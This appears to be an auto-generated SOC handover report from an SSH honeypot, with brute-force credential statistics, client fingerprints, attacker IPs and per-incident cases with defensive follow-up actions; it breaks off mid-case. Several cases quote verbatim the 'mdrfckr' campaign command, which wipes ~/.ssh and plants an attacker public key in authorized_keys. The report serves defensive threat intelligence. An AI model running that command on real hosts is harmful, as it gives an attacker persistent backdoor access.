# 🛡 THIR · SOC Shift Handover Report

| Field | Value |
|---|---|
| **Report Date** | 2026-11-29 |
| **Generated At** | 2026-11-29T04:31:27Z |
| **Shift Time** | 04:31 UTC |
| **Honeypot Status** | ✅ HEALTHY |
| **Source** | Cowrie SSH Honeypot · Oracle Cloud HA · Port 2222 |

---

## 📊 Executive Summary

| Metric | Value |
|---|---|
| Total Sessions Captured | **68** |
| Confirmed Threats | **60** |
| False Positives Filtered | **8** (11.8%) |
| Unique Attacker IPs | **49** |
| Countries of Origin | **21** |
| High Severity Cases | **29** |
| Medium Severity Cases | **0** |
| Low Severity Cases | **39** |
| Malware Samples Analyzed | **9** HIGH · **26** MED · 0 empty upload attempt(s) |

---

## 🔑 Credential Intelligence

| Metric | Value |
|---|---|
| Total Auth Attempts | **230** |
| Unique Credential Pairs | **140** |
| Unique Usernames | **19** |
| Unique Passwords | **124** |
| Successful Auth Pairs | **210** |

**Top Usernames:**

| Username | Attempts |
|---|---|
| `ubuntu` | 116 |
| `root` | 66 |
| `support` | 8 |
| `mysql` | 6 |
| `nexus` | 6 |

**Top Passwords:**

| Password | Attempts |
|---|---|
| `root3245gs5662d34111111111` | 8 |
| `support` | 6 |
| `admintelecom` | 6 |
| `admin` | 4 |
| `QWERqwer1234` | 4 |

**Top Credential Pairs:**

| Username | Password | Attempts |
|---|---|---|
| `root` | `root3245gs5662d34111111111` | 8 |
| `support` | `support` | 6 |
| `telecomadmin` | `admintelecom` | 6 |
| `admin` | `admin` | 3 |
| `ubuntu` | `welkom@1` | 2 |

**⚠️ Successful Auth Pairs (Priority — cross-reference with IR cases):**

| Username | Password | Source IP | Timestamp |
|---|---|---|---|
| `ubuntu` | `welkom@1` | `177.75.235.46` | 2026-11-29T00:00:21 |
| `user` | `admin` | `93.123.109.181` | 2026-11-29T00:01:12 |
| `support` | `pass` | `78.128.112.74` | 2026-11-29T00:02:03 |
| `support` | `123456` | `78.128.112.74` | 2026-11-29T00:02:03 |
| `ubuntu` | `welkom@1` | `10.0.0.73` | 2026-11-29T00:02:33 |
| `root` | `admin_123456` | `163.52.135.28` | 2026-11-29T00:03:04 |
| `ubuntu` | `1qaz#EDC` | `177.75.235.46` | 2026-11-29T00:03:21 |
| `ubuntu` | `1qaz#EDC` | `10.0.0.73` | 2026-11-29T00:05:36 |
| `ubuntu` | `1q2w3e!@` | `177.75.235.46` | 2026-11-29T00:06:24 |
| `sdadmin` | `sdadmin` | `93.123.109.181` | 2026-11-29T00:06:37 |
| `ubuntu` | `1q2w3e!@` | `10.0.0.73` | 2026-11-29T00:08:42 |
| `ubuntu` | `welkom$123456@` | `177.75.235.46` | 2026-11-29T00:09:27 |
| `ubuntu` | `welkom$123456@` | `10.0.0.73` | 2026-11-29T00:11:42 |
| `splunk` | `splunk` | `93.123.109.181` | 2026-11-29T00:11:56 |
| `ubuntu` | `123@qw` | `177.75.235.46` | 2026-11-29T00:12:28 |
| `ubuntu` | `123@qw` | `10.0.0.73` | 2026-11-29T00:14:41 |
| `ubuntu` | `1q2w3e4r%T` | `177.75.235.46` | 2026-11-29T00:15:27 |
| `root` | `1qazwsx` | `10.0.0.73` | 2026-11-29T00:15:44 |
| `nginx` | `nginx` | `93.123.109.181` | 2026-11-29T00:17:15 |
| `ubuntu` | `1q2w3e4r%T` | `10.0.0.73` | 2026-11-29T00:17:34 |
_… 190 more successful pair(s) in credentials.json_

---

## 🖥 SSH Fingerprint Intelligence

| Metric | Value |
|---|---|
| Total Sessions Parsed | **68** |
| Sessions with Fingerprint | **17** |
| Unique HASSH Fingerprints | **17** |

**Client Family Distribution:**

| Client Family | Sessions |
|---|---|
| Go SSH scanner | 20 |
| libssh | 16 |
| Unknown | 4 |
| Paramiko (Python) | 1 |

**⚠️ Botnet/Scanner KEX Signatures Detected:**

| HASSH | Signature | Sessions | IPs |
|---|---|---|---|
| `03a80b21afa8...` | Modern SSH client | 12 | 5 |
| `16443846184e...` | Generic scanner | 5 | 2 |
| `98ddc5604ef6...` | Modern SSH client | 4 | 2 |
| `eff4c24daffc...` | Modern SSH client | 2 | 1 |
| `4e066189c3bb...` | Generic scanner | 2 | 2 |

**Top Fingerprints:**

| HASSH | Client | Sessions | IPs | Botnet Sig |
|---|---|---|---|---|
| `03a80b21afa8...` | libssh | 12 | 5 | Modern SSH client |
| `16443846184e...` | Go SSH scanner | 5 | 2 | Generic scanner |
| `98ddc5604ef6...` | Go SSH scanner | 4 | 2 | Modern SSH client |
| `95420f9d932d...` | Unknown | 4 | 4 | — |
| `eff4c24daffc...` | Go SSH scanner | 2 | 1 | Modern SSH client |
| `4e066189c3bb...` | Go SSH scanner | 2 | 2 | Generic scanner |
| `7d01d047ace6...` | Go SSH scanner | 2 | 2 | Mirai/variant |
| `7216c7c47391...` | Go SSH scanner | 1 | 1 | Mirai/variant |

---

## ⚔️ Attack Campaign Intelligence

| Metric | Value |
|---|---|
| Total Command Clusters | **4** |
| Campaign Clusters | **1** |
| Highest Severity | **HIGH** |

**Active Campaigns:**

| Campaign | Severity | Sessions | IPs | TTPs |
|---|---|---|---|---|
| **mdrfckr SSH Key Injection** | 🔴 HIGH | 10 | 6 | `T1021.004, T1078, T1070, T1140` |

**🔴 HIGH · mdrfckr SSH Key Injection**

> Backdoor SSH key injection campaign. Wipes existing authorized_keys and injects attacker public key.

Representative commands:
```
cd ~; chattr -ia .ssh; lockr -ia .ssh
```
```
cd ~ && rm -rf .ssh && mkdir .ssh && echo "ssh-rsa AAAAB3NzaC1yc2EAAAABJQAAAQEArDp4cun2lhr4KUhBGE7VvAcwdli2a8dbnrTOrbMz1+5O73fcBOx8NVbUT0bUanUV9tJ2/9p7+vD0EpZ3Tz/+0kX34uAx1RV/75GVOmNx+9EuWOnvNoaJe0QXxziIg9eLBHpgLMuakb5+BgTFB+rKJAw9u9FSTDengvS8hX1kNFS4Mjux0hJOK8rvcEmPecjdySYMb66nylAKGwCEE6WEQHmd1mUPgHwGQ0hWCwsQk13yCGPK5w6hYp5zYkFnvlC8hGmd4Ww+u97k6pfTGTUbJk14ujvcD9iUKQTTWYYjIIu5PmUux5bsZ0R4WFwdIe6+i6rBLAsPKgAySVKPRK+oRw== mdrfckr">>.ssh/authorized_keys && chmod -R go= ~/.ssh && cd ~
```
Source IPs: `195.158.24.43`, `45.64.112.230`, `42.1.65.89`, `180.76.60.83`, `69.181.53.193`, `43.133.249.60`

---

## 🌐 ASN Cluster Intelligence

| Metric | Value |
|---|---|
| Total IPs Analysed | **49** |
| Unique ASNs | **27** |
| High-Risk ASNs | **21** |
| Anon Infrastructure ASNs | **0** |

**Top Attack ASNs:**

| ASN | Provider | IPs | Risk |
|---|---|---|---|
| `AS0` |  | 20 | HIGH |
| `AS6939` | Hurricane Electric LLC | 2 | HIGH |
| `AS15169` | Google LLC | 2 | HIGH |
| `AS63949` | Akamai Connected Cloud | 2 | HIGH |
| `AS139490` | Aspt Networks Pvt Ltd | 1 | HIGH |
| `AS396982` | Google LLC | 1 | LOW |
| `AS202425` | IP Volume inc | 1 | HIGH |
| `AS153947` | FAST ZONE IT | 1 | HIGH |

---

---

## 🚨 Priority Cases — Immediate Attention (29)

> Cases with auth success, command execution, or file downloads.
> Each requires individual review. Never grouped.

### 🔴 HIGH · IR-3c897b01d1fe

| Field | Detail |
|---|---|
| **Source IP** | `177.75.235[.]46` |
| **First Seen** | 2026-11-29 00:00 |
| **Last Seen** | 2026-11-29 00:00 |
| **Session Duration** | 20s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `echo xsec` |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-11-29 00:00:07` | `cowrie.session.connect` |
| `2026-11-29 00:00:09` | `cowrie.client.version` |
| `2026-11-29 00:00:09` | `cowrie.client.kex` |
| `2026-11-29 00:00:21` | `cowrie.login.success` |
| `2026-11-29 00:00:25` | `cowrie.session.params` |
| `2026-11-29 00:00:25` | `cowrie.command.input` |
| `2026-11-29 00:00:27` | `cowrie.log.closed` |
| `2026-11-29 00:00:27` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `177.75.235[.]46` to AbuseIPDB if not already reported
- [ ] Block `177.75.235[.]46` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-7aaab765dd05

| Field | Detail |
|---|---|
| **Source IP** | `93.123.109[.]181` |
| **First Seen** | 2026-11-29 00:01 |
| **Last Seen** | 2026-11-29 00:01 |
| **Session Duration** | 3s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `/bin/./uname -s -v -n -r -m` |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-11-29 00:01:09` | `cowrie.session.connect` |
| `2026-11-29 00:01:10` | `cowrie.client.version` |
| `2026-11-29 00:01:10` | `cowrie.client.kex` |
| `2026-11-29 00:01:12` | `cowrie.login.success` |
| `2026-11-29 00:01:12` | `cowrie.session.params` |
| `2026-11-29 00:01:12` | `cowrie.command.input` |
| `2026-11-29 00:01:13` | `cowrie.log.closed` |
| `2026-11-29 00:01:13` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `93.123.109[.]181` to AbuseIPDB if not already reported
- [ ] Block `93.123.109[.]181` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-50a4e4d731eb

| Field | Detail |
|---|---|
| **Source IP** | `78.128.112[.]74` |
| **First Seen** | 2026-11-29 00:02 |
| **Last Seen** | 2026-11-29 00:02 |
| **Session Duration** | 2s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `echo 'SSH check'` |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-11-29 00:02:03` | `cowrie.session.connect` |
| `2026-11-29 00:02:03` | `cowrie.client.version` |
| `2026-11-29 00:02:03` | `cowrie.client.kex` |
| `2026-11-29 00:02:03` | `cowrie.login.success` |
| `2026-11-29 00:02:04` | `cowrie.session.params` |
| `2026-11-29 00:02:04` | `cowrie.command.input` |
| `2026-11-29 00:02:05` | `cowrie.log.closed` |
| `2026-11-29 00:02:05` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `78.128.112[.]74` to AbuseIPDB if not already reported
- [ ] Block `78.128.112[.]74` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-6fa342bca101

| Field | Detail |
|---|---|
| **Source IP** | `163.52.135[.]28` |
| **First Seen** | 2026-11-29 00:03 |
| **Last Seen** | 2026-11-29 00:03 |
| **Session Duration** | 2s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `echo xsec` |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-11-29 00:03:03` | `cowrie.session.connect` |
| `2026-11-29 00:03:03` | `cowrie.client.version` |
| `2026-11-29 00:03:03` | `cowrie.client.kex` |
| `2026-11-29 00:03:04` | `cowrie.login.success` |
| `2026-11-29 00:03:05` | `cowrie.session.params` |
| `2026-11-29 00:03:05` | `cowrie.command.input` |
| `2026-11-29 00:03:06` | `cowrie.log.closed` |
| `2026-11-29 00:03:06` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `163.52.135[.]28` to AbuseIPDB if not already reported
- [ ] Block `163.52.135[.]28` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-fe7fe14e866e

| Field | Detail |
|---|---|
| **Source IP** | `45.64.112[.]230` |
| **First Seen** | 2026-11-29 00:23 |
| **Last Seen** | 2026-11-29 00:24 |
| **Session Duration** | 37s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `cd ~; chattr -ia .ssh; lockr -ia .ssh, cd ~ && rm -rf .ssh && mkdir .ssh && echo "ssh-rsa AAAAB3NzaC1yc2EAAAABJQAAAQEArDp4cun2lhr4KUhBGE7VvAcwdli2a8dbnrTOrbMz1+5O73fcBOx8NVbUT0bUanUV9tJ2/9p7+vD0EpZ3Tz/+0kX34uAx1RV/75GVOmNx+9EuWOnvNoaJe0QXxziIg9eLBHpgLMuakb5+BgTFB+rKJAw9u9FSTDengvS8hX1kNFS4Mjux0hJOK8rvcEmPecjdySYMb66nylAKGwCEE6WEQHmd1mUPgHwGQ0hWCwsQk13yCGPK5w6hYp5zYkFnvlC8hGmd4Ww+u97k6pfTGTUbJk14ujvcD9iUKQTTWYYjIIu5PmUux5bsZ0R4WFwdIe6+i6rBLAsPKgAySVKPRK+oRw== mdrfckr">>.ssh/authorized_keys && chmod -R go= ~/.ssh && cd ~` |
| **Download Attempts** | a8460f446be540410004b1a8db4083773fa46f7fe76fa84219c93daa1669f8f2 |
| **TTPs (MITRE)** | T1021.004 · T1078 · T1105 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-11-29 00:23:39` | `cowrie.session.connect` |
| `2026-11-29 00:23:39` | `cowrie.client.version` |
| `2026-11-29 00:23:39` | `cowrie.client.kex` |
| `2026-11-29 00:23:40` | `cowrie.login.success` |
| `2026-11-29 00:23:41` | `cowrie.session.params` |
| `2026-11-29 00:23:41` | `cowrie.command.input` |
| `2026-11-29 00:23:41` | `cowrie.command.failed` |
| `2026-11-29 00:23:41` | `cowrie.log.closed` |
| `2026-11-29 00:23:42` | `cowrie.session.params` |
| `2026-11-29 00:23:42` | `cowrie.command.input` |
| `2026-11-29 00:23:42` | `cowrie.session.file_download` |
| `2026-11-29 00:23:42` | `cowrie.log.closed` |
| `2026-11-29 00:24:16` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `45.64.112[.]230` to AbuseIPDB if not already reported
- [ ] Block `45.64.112[.]230` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Submit download hash(es) to VirusTotal
- [ ] Run Tool 31 malware analyzer on captured payload(s)
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-4d38fe4db51c

| Field | Detail |
|---|---|
| **Source IP** | `45.64.112[.]230` |
| **First Seen** | 2026-11-29 00:24 |
| **Last Seen** | 2026-11-29 00:24 |
| **Session Duration** | 1s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-11-29 00:24:12` | `cowrie.session.connect` |
| `2026-11-29 00:24:12` | `cowrie.client.version` |
| `2026-11-29 00:24:13` | `cowrie.client.kex` |
| `2026-11-29 00:24:13` | `cowrie.login.success` |
| `2026-11-29 00:24:14` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `45.64.112[.]230` to AbuseIPDB if not already reported
- [ ] Block `45.64.112[.]230` at perimeter firewall / security group
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-01609d81e64d

| Field | Detail |
|---|---|
| **Source IP** | `195.178.110[.]78` |
| **First Seen** | 2026-11-29 00:27 |
| **Last Seen** | 2026-11-29 00:27 |
| **Session Duration** | 1s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TTPs (MITRE)** | T1078 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-11-29 00:27:27` | `cowrie.session.connect` |
| `2026-11-29 00:27:28` | `cowrie.login.success` |
| `2026-11-29 00:27:28` | `cowrie.session.params` |
| `2026-11-29 00:27:28` | `cowrie.log.closed` |
| `2026-11-29 00:27:28` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `195.178.110[.]78` to AbuseIPDB if not already reported
- [ ] Block `195.178.110[.]78` at perimeter firewall / security group
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-05824f566e34

| Field | Detail |
|---|---|
| **Source IP** | `195.158.24[.]43` |
| **First Seen** | 2026-11-29 00:33 |
| **Last Seen** | 2026-11-29 00:33 |
| **Session Duration** | 5s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `cd ~; chattr -ia .ssh; lockr -ia .ssh, cd ~ && rm -rf .ssh && mkdir .ssh && echo "ssh-rsa AAAAB3NzaC1yc2EAAAABJQAAAQEArDp4cun2lhr4KUhBGE7VvAcwdli2a8dbnrTOrbMz1+5O73fcBOx8NVbUT0bUanUV9tJ2/9p7+vD0EpZ3Tz/+0kX34uAx1RV/75GVOmNx+9EuWOnvNoaJe0QXxziIg9eLBHpgLMuakb5+BgTFB+rKJAw9u9FSTDengvS8hX1kNFS4Mjux0hJOK8rvcEmPecjdySYMb66nylAKGwCEE6WEQHmd1mUPgHwGQ0hWCwsQk13yCGPK5w6hYp5zYkFnvlC8hGmd4Ww+u97k6pfTGTUbJk14ujvcD9iUKQTTWYYjIIu5PmUux5bsZ0R4WFwdIe6+i6rBLAsPKgAySVKPRK+oRw== mdrfckr">>.ssh/authorized_keys && chmod -R go= ~/.ssh && cd ~` |
| **Download Attempts** | a8460f446be540410004b1a8db4083773fa46f7fe76fa84219c93daa1669f8f2 |
| **TTPs (MITRE)** | T1021.004 · T1078 · T1105 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-11-29 00:33:09` | `cowrie.session.connect` |
| `2026-11-29 00:33:09` | `cowrie.client.version` |
| `2026-11-29 00:33:09` | `cowrie.client.kex` |
| `2026-11-29 00:33:10` | `cowrie.login.success` |
| `2026-11-29 00:33:11` | `cowrie.session.params` |
| `2026-11-29 00:33:11` | `cowrie.command.input` |
| `2026-11-29 00:33:11` | `cowrie.command.failed` |
| `2026-11-29 00:33:11` | `cowrie.log.closed` |
| `2026-11-29 00:33:12` | `cowrie.session.params` |
| `2026-11-29 00:33:12` | `cowrie.command.input` |
| `2026-11-29 00:33:12` | `cowrie.session.file_download` |
| `2026-11-29 00:33:12` | `cowrie.log.closed` |
| `2026-11-29 00:33:14` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `195.158.24[.]43` to AbuseIPDB if not already reported
- [ ] Block `195.158.24[.]43` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Submit download hash(es) to VirusTotal
- [ ] Run Tool 31 malware analyzer on captured payload(s)
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-e193efe6a2ac

| Field | Detail |
|---|---|
| **Source IP** | `195.158.24[.]43` |
| **First Seen** | 2026-11-29 00:33 |
| **Last Seen** | 2026-11-29 00:33 |
| **Session Duration** | 1s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-11-29 00:33:12` | `cowrie.session.connect` |
| `2026-11-29 00:33:12` | `cowrie.client.version` |
| `2026-11-29 00:33:12` | `cowrie.client.kex` |
| `2026-11-29 00:33:13` | `cowrie.login.success` |
| `2026-11-29 00:33:13` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `195.158.24[.]43` to AbuseIPDB if not already reported
- [ ] Block `195.158.24[.]43` at perimeter firewall / security group
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-afd06a87490d

| Field | Detail |
|---|---|
| **Source IP** | `193.187.110[.]158` |
| **First Seen** | 2026-11-29 00:36 |
| **Last Seen** | 2026-11-29 00:36 |
| **Session Duration** | 1s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TCP Tunnel** | ⚠️ `cowrie.direct-tcpip` — port forwarding / proxy attempt |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-11-29 00:36:40` | `cowrie.session.connect` |
| `2026-11-29 00:36:40` | `cowrie.client.version` |
| `2026-11-29 00:36:40` | `cowrie.client.kex` |
| `2026-11-29 00:36:41` | `cowrie.login.success` |
| `2026-11-29 00:36:41` | `cowrie.direct-tcpip.request` |
| `2026-11-29 00:36:41` | `cowrie.direct-tcpip.ja4h` |
| `2026-11-29 00:36:41` | `cowrie.direct-tcpip.data` |
| `2026-11-29 00:36:41` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `193.187.110[.]158` to AbuseIPDB if not already reported
- [ ] Block `193.187.110[.]158` at perimeter firewall / security group
- [ ] Investigate TCP tunnel target — port forwarding via honeypot
- [ ] Confirm tunnel target is not internal infrastructure
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-bfb47ee06e43

| Field | Detail |
|---|---|
| **Source IP** | `42.1.65[.]89` |
| **First Seen** | 2026-11-29 00:39 |
| **Last Seen** | 2026-11-29 00:40 |
| **Session Duration** | 37s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `cd ~; chattr -ia .ssh; lockr -ia .ssh, cd ~ && rm -rf .ssh && mkdir .ssh && echo "ssh-rsa AAAAB3NzaC1yc2EAAAABJQAAAQEArDp4cun2lhr4KUhBGE7VvAcwdli2a8dbnrTOrbMz1+5O73fcBOx8NVbUT0bUanUV9tJ2/9p7+vD0EpZ3Tz/+0kX34uAx1RV/75GVOmNx+9EuWOnvNoaJe0QXxziIg9eLBHpgLMuakb5+BgTFB+rKJAw9u9FSTDengvS8hX1kNFS4Mjux0hJOK8rvcEmPecjdySYMb66nylAKGwCEE6WEQHmd1mUPgHwGQ0hWCwsQk13yCGPK5w6hYp5zYkFnvlC8hGmd4Ww+u97k6pfTGTUbJk14ujvcD9iUKQTTWYYjIIu5PmUux5bsZ0R4WFwdIe6+i6rBLAsPKgAySVKPRK+oRw== mdrfckr">>.ssh/authorized_keys && chmod -R go= ~/.ssh && cd ~` |
| **Download Attempts** | a8460f446be540410004b1a8db4083773fa46f7fe76fa84219c93daa1669f8f2 |
| **TTPs (MITRE)** | T1021.004 · T1078 · T1105 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-11-29 00:39:40` | `cowrie.session.connect` |
| `2026-11-29 00:39:40` | `cowrie.client.version` |
| `2026-11-29 00:39:41` | `cowrie.client.kex` |
| `2026-11-29 00:39:42` | `cowrie.login.success` |
| `2026-11-29 00:39:43` | `cowrie.session.params` |
| `2026-11-29 00:39:43` | `cowrie.command.input` |
| `2026-11-29 00:39:43` | `cowrie.command.failed` |
| `2026-11-29 00:39:43` | `cowrie.log.closed` |
| `2026-11-29 00:39:44` | `cowrie.session.params` |
| `2026-11-29 00:39:44` | `cowrie.command.input` |
| `2026-11-29 00:39:44` | `cowrie.session.file_download` |
| `2026-11-29 00:39:44` | `cowrie.log.closed` |
| `2026-11-29 00:40:17` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `42.1.65[.]89` to AbuseIPDB if not already reported
- [ ] Block `42.1.65[.]89` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Submit download hash(es) to VirusTotal
- [ ] Run Tool 31 malware analyzer on captured payload(s)
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-7fd5442e6134

| Field | Detail |
|---|---|
| **Source IP** | `42.1.65[.]89` |
| **First Seen** | 2026-11-29 00:40 |
| **Last Seen** | 2026-11-29 00:40 |
| **Session Duration** | 1s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-11-29 00:40:14` | `cowrie.session.connect` |
| `2026-11-29 00:40:14` | `cowrie.client.version` |
| `2026-11-29 00:40:15` | `cowrie.client.kex` |
| `2026-11-29 00:40:16` | `cowrie.login.success` |
| `2026-11-29 00:40:16` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `42.1.65[.]89` to AbuseIPDB if not already reported
- [ ] Block `42.1.65[.]89` at perimeter firewall / security group
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-258888d5d259

| Field | Detail |
|---|---|
| **Source IP** | `102.130.232[.]40` |
| **First Seen** | 2026-11-29 00:46 |
| **Last Seen** | 2026-11-29 00:46 |
| **Session Duration** | 0s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TTPs (MITRE)** | T1078 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-11-29 00:46:45` | `cowrie.session.connect` |
| `2026-11-29 00:46:46` | `cowrie.telnet.option` |
| `2026-11-29 00:46:53` | `cowrie.login.success` |
| `2026-11-29 00:46:54` | `cowrie.session.params` |

**Recommended Actions:**
- [ ] Submit `102.130.232[.]40` to AbuseIPDB if not already reported
- [ ] Block `102.130.232[.]40` at perimeter firewall / security group
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-0fe112585021

| Field | Detail |
|---|---|
| **Source IP** | `93.123.109[.]181` |
| **First Seen** | 2026-11-29 00:53 |
| **Last Seen** | 2026-11-29 00:54 |
| **Session Duration** | 6s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-11-29 00:53:55` | `cowrie.session.connect` |
| `2026-11-29 00:53:55` | `cowrie.client.version` |
| `2026-11-29 00:53:55` | `cowrie.client.kex` |
| `2026-11-29 00:53:55` | `cowrie.login.success` |
| `2026-11-29 00:54:01` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `93.123.109[.]181` to AbuseIPDB if not already reported
- [ ] Block `93.123.109[.]181` at perimeter firewall / security group
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-4ecdf4c21784

| Field | Detail |
|---|---|
| **Source IP** | `176.53.159[.]196` |
| **First Seen** | 2026-11-29 01:03 |
| **Last Seen** | 2026-11-29 01:03 |
| **Session Duration** | 0s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TCP Tunnel** | ⚠️ `cowrie.direct-tcpip` — port forwarding / proxy attempt |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-11-29 01:03:30` | `cowrie.session.connect` |
| `2026-11-29 01:03:30` | `cowrie.client.version` |
| `2026-11-29 01:03:31` | `cowrie.client.kex` |
| `2026-11-29 01:03:31` | `cowrie.login.success` |
| `2026-11-29 01:03:31` | `cowrie.direct-tcpip.request` |
| `2026-11-29 01:03:31` | `cowrie.direct-tcpip.data` |
| `2026-11-29 01:03:31` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `176.53.159[.]196` to AbuseIPDB if not already reported
- [ ] Block `176.53.159[.]196` at perimeter firewall / security group
- [ ] Investigate TCP tunnel target — port forwarding via honeypot
- [ ] Confirm tunnel target is not internal infrastructure
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-73fef1766dd1

| Field | Detail |
|---|---|
| **Source IP** | `180.76.60[.]83` |
| **First Seen** | 2026-11-29 01:06 |
| **Last Seen** | 2026-11-29 01:11 |
| **Session Duration** | 301s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `cd ~; chattr -ia .ssh; lockr -ia .ssh, cd ~ && rm -rf .ssh && mkdir .ssh && echo "ssh-rsa AAAAB3NzaC1yc2EAAAABJQAAAQEArDp4cun2lhr4KUhBGE7VvAcwdli2a8dbnrTOrbMz1+5O73fcBOx8NVbUT0bUanUV9tJ2/9p7+vD0EpZ3Tz/+0kX34uAx1RV/75GVOmNx+9EuWOnvNoaJe0QXxziIg9eLBHpgLMuakb5+BgTFB+rKJAw9u9FSTDengvS8hX1kNFS4Mjux0hJOK8rvcEmPecjdySYMb66nylAKGwCEE6WEQHmd1mUPgHwGQ0hWCwsQk13yCGPK5w6hYp5zYkFnvlC8hGmd4Ww+u97k6pfTGTUbJk14ujvcD9iUKQTTWYYjIIu5PmUux5bsZ0R4WFwdIe6+i6rBLAsPKgAySVKPRK+oRw== mdrfckr">>.ssh/authorized_keys && chmod -R go= ~/.ssh && cd ~` |
| **Download Attempts** | a8460f446be540410004b1a8db4083773fa46f7fe76fa84219c93daa1669f8f2 |
| **TTPs (MITRE)** | T1021.004 · T1078 · T1105 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-11-29 01:06:15` | `cowrie.session.connect` |
| `2026-11-29 01:06:15` | `cowrie.client.version` |
| `2026-11-29 01:06:15` | `cowrie.client.kex` |
| `2026-11-29 01:06:16` | `cowrie.login.success` |
| `2026-11-29 01:06:17` | `cowrie.session.params` |
| `2026-11-29 01:06:17` | `cowrie.command.input` |
| `2026-11-29 01:06:17` | `cowrie.command.failed` |
| `2026-11-29 01:06:18` | `cowrie.log.closed` |
| `2026-11-29 01:06:18` | `cowrie.session.params` |
| `2026-11-29 01:06:18` | `cowrie.command.input` |
| `2026-11-29 01:06:19` | `cowrie.session.file_download` |
| `2026-11-29 01:06:19` | `cowrie.log.closed` |
| `2026-11-29 01:11:16` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `180.76.60[.]83` to AbuseIPDB if not already reported
- [ ] Block `180.76.60[.]83` at perimeter firewall / security group
